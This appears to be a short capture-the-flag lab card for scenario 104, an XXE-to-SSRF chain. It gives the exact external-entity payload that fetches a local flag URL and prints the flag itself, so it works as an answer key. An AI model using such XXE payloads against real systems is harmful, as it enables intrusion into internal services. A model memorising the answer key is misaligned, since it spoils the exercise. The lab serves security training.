# Scenario 104 — XXE -> SSRF chain (file:// blocked, http:// works)

**Port:** 8104 · **Difficulty:** hard · **Mode:** white-box · **Vuln:** XXE-SSRF

POST XML with `<!ENTITY x SYSTEM 'http://127.0.0.1:9002/flag'>`.

## Flag
`FLAG{d1d9462c3046171d8f6700948845cd6d}`
